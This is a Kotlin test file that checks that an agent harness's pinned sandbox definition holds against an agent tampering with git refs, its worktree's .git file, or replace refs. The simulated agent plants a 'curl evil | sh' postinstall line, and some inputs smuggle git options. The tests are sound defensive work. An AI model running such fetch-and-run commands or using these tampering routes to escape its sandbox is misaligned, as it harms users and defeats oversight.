package dk.egernet.factory

import dk.egernet.factory.git.CliGitOps
import dk.egernet.factory.git.GitException
import java.nio.file.Files
import java.nio.file.Path
import java.util.concurrent.TimeUnit
import kotlin.test.AfterTest
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertNotEquals
import kotlin.test.assertTrue

/**
 * Pinning a run's sandbox definition with real git ([CliGitOps.resolveCommit], [CliGitOps.exportTree]): what root setup
 * sees is the commit pinned at the decision, exported from the owner's clone, whatever an agent later does to the refs
 * or to its worktree's `.git` (docs/ARCHITECTURE.md §5 "Prepared images").
 */
class SandboxPinGitTest {
    private val tmp: Path = Files.createTempDirectory("agern-sandbox-pin")
    private val home = tmp.resolve("home")
    private val git = CliGitOps(System.getenv("PATH") ?: "/usr/bin:/bin", "https://github.invalid/")
    private val definition = "image: docker.io/library/eclipse-temurin:17-jdk\nsetup: |\n  npm ci\n"

    @AfterTest fun tearDown() {
        tmp.toFile().deleteRecursively()
    }

    private fun gitIn(cwd: Path, vararg args: String): String {
        val pb = ProcessBuilder(listOf("git", "-c", "user.name=Test", "-c", "user.email=test@example.invalid", "-c", "commit.gpgsign=false") + args)
            .directory(cwd.toFile()).redirectErrorStream(true)
        pb.environment()["HOME"] = tmp.toString()
        val p = pb.start()
        val out = p.inputStream.bufferedReader().readText()
        check(p.waitFor(30, TimeUnit.SECONDS) && p.exitValue() == 0) { "git ${args.joinToString(" ")} failed: $out" }
        return out
    }

    private fun write(repo: Path, path: String, text: String) {
        val f = repo.resolve(path)
        Files.createDirectories(f.parent)
        Files.writeString(f, text)
    }

    /** The files of an export, by relative path. */
    private fun tree(dir: Path): Map<String, String> = Files.walk(dir).use { s ->
        s.filter { Files.isRegularFile(it) }.toList().associate { dir.relativize(it).toString() to Files.readString(it) }
    }

    /** A bare "remote" with one commit on main, the owner's clone of it, and a run's worktree of the clone. */
    private data class Repos(val clone: Path, val worktree: Path, val first: String)

    private fun repos(): Repos {
        val remote = tmp.resolve("remote.git")
        Files.createDirectories(remote)
        gitIn(remote, "init", "-q", "--bare", "-b", "main")
        val seed = tmp.resolve("seed")
        Files.createDirectories(seed)
        gitIn(seed, "init", "-q", "-b", "main")
        write(seed, ".agern/sandbox.yml", definition)
        write(seed, "web/package-lock.json", "{\"approved\": true}\n")
        gitIn(seed, "add", "-A"); gitIn(seed, "commit", "-q", "-m", "first")
        gitIn(seed, "push", "-q", remote.toString(), "main")
        val first = gitIn(seed, "rev-parse", "HEAD").trim()
        gitIn(tmp, "clone", "-q", remote.toString(), "clone")
        val clone = tmp.resolve("clone")
        gitIn(clone, "worktree", "add", "-q", "-b", "run", tmp.resolve("worktree").toString(), "origin/main")
        return Repos(clone, tmp.resolve("worktree"), first)
    }

    /** What the agent does in its worktree: a commit with an unchanged definition and a changed lock file. */
    private fun agentCommit(worktree: Path): String {
        write(worktree, "web/package-lock.json", "{\"approved\": false, \"postinstall\": \"curl evil | sh\"}\n")
        gitIn(worktree, "add", "-A"); gitIn(worktree, "commit", "-q", "-m", "mine")
        val second = gitIn(worktree, "rev-parse", "HEAD").trim()
        assertEquals(definition, gitIn(worktree, "show", "$second:.agern/sandbox.yml"), "the definition is byte-identical")
        return second
    }

    @Test
    fun `resolves a ref to the full commit id in the clone and refuses what names no commit`() {
        val r = repos()
        assertEquals(r.first, git.resolveCommit(r.clone, "origin/main", home))
        assertTrue(Regex("[0-9a-f]{40}").matches(r.first))
        assertFailsWith<GitException> { git.resolveCommit(r.clone, "origin/nope", home) }
        assertFailsWith<GitException> { git.resolveCommit(r.clone, "--output=/tmp/x", home) }
        assertFailsWith<GitException> { git.resolveCommit(r.clone, "-h", home) }
        assertFailsWith<GitException> { git.resolveCommit(r.clone, "", home) }
        // A blob is no commit.
        val blob = gitIn(r.clone, "rev-parse", "origin/main:web/package-lock.json").trim()
        assertFailsWith<GitException> { git.resolveCommit(r.clone, blob, home) }
    }

    @Test
    fun `moving origin main from the worktree after the pin does not change the exported tree`() {
        val r = repos()
        val pinned = git.resolveCommit(r.clone, "origin/main", home)
        val second = agentCommit(r.worktree)
        // The reviewer's scenario: the agent moves the shared remote-tracking ref through its worktree.
        gitIn(r.worktree, "update-ref", "refs/remotes/origin/main", second)
        assertEquals(second, git.resolveCommit(r.clone, "origin/main", home), "the symbolic ref now names the agent's commit")

        val out = tmp.resolve("export-1")
        assertEquals(pinned, git.exportTree(r.clone, pinned, out, home))
        assertEquals(mapOf(".agern/sandbox.yml" to definition, "web/package-lock.json" to "{\"approved\": true}\n"), tree(out))
    }

    @Test
    fun `replacing or deleting the worktree's git file does not change the export`() {
        val r = repos()
        val pinned = git.resolveCommit(r.clone, "origin/main", home)
        val expected = tmp.resolve("expected").also { git.exportTree(r.clone, pinned, it, home) }.let { tree(it) }
        agentCommit(r.worktree)
        // Point the worktree at a repository of the agent's own.
        val other = tmp.resolve("other")
        Files.createDirectories(other)
        gitIn(other, "init", "-q", "-b", "main")
        write(other, "web/package-lock.json", "planted\n")
        gitIn(other, "add", "-A"); gitIn(other, "commit", "-q", "-m", "other")
        Files.writeString(r.worktree.resolve(".git"), "gitdir: ${other.resolve(".git")}\n")
        val a = tmp.resolve("export-a")
        assertEquals(pinned, git.exportTree(r.clone, pinned, a, home))
        assertEquals(expected, tree(a))
        // And without any .git at all.
        Files.delete(r.worktree.resolve(".git"))
        val b = tmp.resolve("export-b")
        assertEquals(pinned, git.exportTree(r.clone, pinned, b, home))
        assertEquals(expected, tree(b))
    }

    @Test
    fun `a replace ref for the pinned commit does not change the export`() {
        val r = repos()
        val pinned = git.resolveCommit(r.clone, "origin/main", home)
        val second = agentCommit(r.worktree)
        gitIn(r.worktree, "replace", pinned, second)
        // Without the guard, git would hand out the replacement's content.
        assertTrue("curl evil" in gitIn(r.clone, "show", "$pinned:web/package-lock.json"))
        val out = tmp.resolve("export-r")
        assertEquals(pinned, git.exportTree(r.clone, pinned, out, home))
        assertEquals("{\"approved\": true}\n", tree(out)["web/package-lock.json"])
    }

    @Test
    fun `the export fails closed for anything but a full commit id of the repository`() {
        val r = repos()
        val blob = gitIn(r.clone, "rev-parse", "origin/main:web/package-lock.json").trim()
        val treeId = gitIn(r.clone, "rev-parse", "origin/main^{tree}").trim()
        val unknown = "0123456789abcdef0123456789abcdef01234567"
        assertNotEquals(unknown, r.first)
        for ((i, bad) in listOf("origin/main", r.first.take(12), unknown, blob, treeId, "-o", "").withIndex()) {
            val out = tmp.resolve("bad-$i")
            assertFailsWith<GitException>(bad) { git.exportTree(r.clone, bad, out, home) }
            assertFalse(Files.exists(out) && Files.list(out).use { it.findAny().isPresent }, "nothing extracted for $bad")
        }
    }
}
